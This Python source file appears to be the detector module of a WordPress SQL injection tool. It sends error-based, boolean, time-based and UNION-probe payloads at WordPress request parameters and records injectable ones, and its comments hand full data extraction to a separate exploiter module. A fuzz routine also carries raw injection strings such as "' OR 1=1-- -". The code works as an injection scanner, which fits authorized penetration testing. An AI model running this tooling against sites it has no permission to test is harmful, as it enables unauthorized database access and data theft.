"""
Detector — fires payload sets at target vectors and looks for evidence
of injection (response delta, error signatures, time delay, marker reflection).
"""
import time
import statistics
from dataclasses import dataclass, field
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urljoin, urlparse, parse_qsl, urlencode, urlunparse

from wpsqli.targets.vectors import WP_VECTORS, get_vector
from wpsqli.payloads.boolean import BooleanPayloads
from wpsqli.payloads.error_based import ErrorPayloads
from wpsqli.payloads.time_based import TimePayloads
from wpsqli.payloads.union import UnionPayloads


@dataclass
class Finding:
    vector: str
    method: str
    url: str
    param: str
    technique: str
    payload: str
    evidence: str
    confidence: float = 0.0
    extras: dict = field(default_factory=dict)


class Detector:
    def __init__(self, session, threads=8):
        self.s = session
        self.threads = threads

    # ---- main entry ----
    def run(self, url, vectors=None, params=None, method="GET", all_vectors=False):
        findings = []
        targets = self._build_targets(url, vectors, params, method, all_vectors)

        with ThreadPoolExecutor(max_workers=self.threads) as ex:
            futures = [ex.submit(self._test_target, t) for t in targets]
            for fut in as_completed(futures):
                findings.extend(fut.result() or [])
        return findings

    # ---- target expansion ----
    def _build_targets(self, base_url, vectors, params, method, all_vectors):
        targets = []
        if all_vectors or vectors is None:
            chosen = WP_VECTORS
        elif vectors == ["generic"]:
            # Generic = test exactly the URL the user supplied. Do NOT rewrite
            # the path or strip query params — those existing params are often
            # what gates the handler (e.g. ?action=foo for admin-ajax).
            chosen = [{
                "name": "generic", "method": method,
                "url": base_url,
                "params": params or self._params_from_url(base_url),
            }]
        else:
            chosen = [v for v in (get_vector(n) for n in vectors) if v]

        for v in chosen:
            # Predefined WP vectors carry a "path"; generic carries a full "url".
            full_url = v.get("url") or urljoin(base_url, v["path"])
            for p in (params or v.get("params", [])):
                targets.append({
                    "vector": v["name"],
                    "method": v.get("method", method),
                    "url": full_url,
                    "param": p,
                })
        return targets

    @staticmethod
    def _params_from_url(url):
        return [k for k, _ in parse_qsl(urlparse(url).query)]

    # ---- probing ----
    def _test_target(self, t):
        results = []
        baseline = self._send(t, value="1")
        if baseline is None:
            return results

        # 1. ERROR-BASED
        for pl in ErrorPayloads().build():
            r = self._send(t, value="1" + pl.raw)
            if r and self._has_sql_error(r.text):
                results.append(self._finding(t, "error", pl.raw, "DB error string in response", 0.95))
                break

        # 2. BOOLEAN-BASED
        bp = BooleanPayloads().build()
        truthy = [p for p in bp if "TRUE" in p.description]
        falsy  = [p for p in bp if "FALSE" in p.description]
        for tp, fp in zip(truthy, falsy):
            rt = self._send(t, value="1" + tp.raw)
            rf = self._send(t, value="1" + fp.raw)
            if rt and rf and self._significant_diff(rt.text, rf.text, baseline.text):
                results.append(self._finding(t, "boolean", tp.raw,
                    f"len(true)={len(rt.text)} vs len(false)={len(rf.text)}", 0.85))
                break

        # 3. TIME-BASED
        for pl in TimePayloads().build(delay=5):
            t0 = time.time()
            r = self._send(t, value="1" + pl.raw)
            elapsed = time.time() - t0
            if elapsed >= 4.5:
                results.append(self._finding(t, "time", pl.raw,
                    f"delay={elapsed:.2f}s", 0.9))
                break

        # 4. UNION (column count probe only — full extraction in Exploiter)
        for pl in UnionPayloads().build(columns_max=10):
            if "UNION SELECT NULL" not in pl.raw:
                continue
            r = self._send(t, value="1" + pl.raw)
            if r and not self._has_sql_error(r.text) and r.status_code == 200:
                if self._significant_diff(r.text, baseline.text, baseline.text):
                    results.append(self._finding(t, "union", pl.raw,
                        "200 OK with UNION", 0.6))
                    break
        return results

    # ---- helpers ----
    def _send(self, t, value):
        try:
            if t["method"].upper() == "GET":
                u = self._inject_get(t["url"], t["param"], value)
                return self.s.get(u, timeout=self.s.request_timeout)
            else:
                return self.s.post(t["url"], data={t["param"]: value},
                                   timeout=self.s.request_timeout)
        except Exception:
            return None

    @staticmethod
    def _inject_get(url, param, value):
        u = urlparse(url)
        q = dict(parse_qsl(u.query))
        q[param] = value
        return urlunparse(u._replace(query=urlencode(q, doseq=True)))

    @staticmethod
    def _has_sql_error(body):
        return any(sig.lower() in body.lower() for sig in ErrorPayloads.ERROR_SIGNATURES)

    @staticmethod
    def _significant_diff(a, b, baseline, threshold=0.05):
        la, lb, lbase = len(a), len(b), len(baseline)
        if max(la, lb) == 0:
            return False
        delta = abs(la - lb) / max(la, lb)
        return delta > threshold

    @staticmethod
    def _finding(t, tech, payload, evidence, conf):
        return Finding(
            vector=t["vector"], method=t["method"], url=t["url"],
            param=t["param"], technique=tech, payload=payload,
            evidence=evidence, confidence=conf,
        )

    # ---- fuzz mode ----
    def fuzz(self, url, wordlist=None):
        words = []
        if wordlist:
            with open(wordlist) as f:
                words = [l.strip() for l in f if l.strip()]
        else:
            words = ["'", "\"", ")", "';", "-- -", "' OR 1=1-- -"]
        for w in words:
            t = {"vector": "fuzz", "method": "GET", "url": url, "param": "id"}
            r = self._send(t, value=w)
            if r and self._has_sql_error(r.text):
                print(f"[+] {w!r} triggered DB error")
